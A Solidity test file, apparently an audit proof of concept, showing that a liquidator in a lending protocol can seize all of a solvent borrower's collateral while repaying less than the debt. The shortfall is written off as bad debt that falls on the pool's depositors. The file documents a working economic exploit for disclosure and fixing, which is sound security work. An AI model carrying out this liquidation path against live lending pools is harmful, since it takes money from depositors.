// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.34;

import {PoCBase} from "./PoCBase.t.sol";
import {IPool} from "src/pool/interfaces/IPool.sol";

/// @notice Shows that a liquidator can deliberately leave avoidable bad debt for the pool by
///         seizing every collateral while repaying less than the full debt. Because
///         `TargetHealthLiquidationEngine` skips `_checkDust` when no collateral is left and
///         `LendingCore.liquidate` writes off every remaining borrow whenever the loan has no
///         collateral left, the liquidator's most profitable path is the one that socialises the
///         largest amount of debt, even when the collateral is worth more than the debt.
contract ManufacturedBadDebtPoC is PoCBase {
    function test_liquidatorManufacturesBadDebtOnSolventLoan() public {
        // Alice supplies USDC so Bob can borrow it.
        _supply(alice, usdcPool, 100_000e6);

        // Bob posts 0.54 WETH. At $2000 that is $1080 of collateral.
        uint256 wethCollateral = 0.54e18;
        _depositCollateral(bob, wethPool, wethCollateral);
        assertEq(wethPool.collateralOf(bob), wethCollateral);

        // He borrows 800 USDC; health = 0.8 * 1080 / 800 = 1.08 (>= min 1.05), so it is accepted.
        _borrow(bob, usdcPool, 800e6);
        assertEq(usdcPool.debtOf(bob), 800e6);
        assertEq(_health(bob), 1.08e18);

        // WETH falls to $1600: collateral is now worth $864 and health is 0.864, so the loan is liquidatable.
        _setPrice(wethPool, 1600e18);
        assertEq(_isLiquidatable(bob), true);
        assertEq(_health(bob), 0.864e18);

        // The collateral ($864) is still worth MORE than the debt ($800): the shortfall is avoidable.
        uint256 collateralValue = 864e18;
        uint256 debt = 800e6;
        assertGt(collateralValue, debt * 1e12); // both in 18dp

        uint256 poolAssetsBefore = usdcPool.totalAssets();

        // Carol liquidates, repaying 790 USDC and seizing all 0.54 WETH (worth $864 at the current price).
        // Required repayment at the 10% max bonus is 864 / 1.1 = 785.45 USDC, so 790 is enough.
        uint256 repay = 790e6;
        _liquidate(carol, bob, IPool(address(wethPool)), wethCollateral, IPool(address(usdcPool)), repay);

        // Bob's collateral is all gone.
        assertEq(wethPool.collateralOf(bob), 0);
        assertEq(weth.balanceOf(carol), wethCollateral);

        // Yet Bob owes nothing: the 10 USDC left over was written off as bad debt.
        assertEq(usdcPool.debtOf(bob), 0);

        // The pool lost the written-off 10 USDC even though the collateral covered the whole debt.
        uint256 poolAssetsAfter = usdcPool.totalAssets();
        assertEq(poolAssetsBefore - poolAssetsAfter, debt - repay);
        assertEq(debt - repay, 10e6);

        // Carol paid $790 and received $864 of collateral: a $74 profit, of which $10 came straight
        // out of the pool's depositors rather than out of Bob's collateral.
        assertEq(usdc.balanceOf(carol), 1_000_000e6 - repay);
        assertEq(weth.balanceOf(carol), wethCollateral);
    }
}
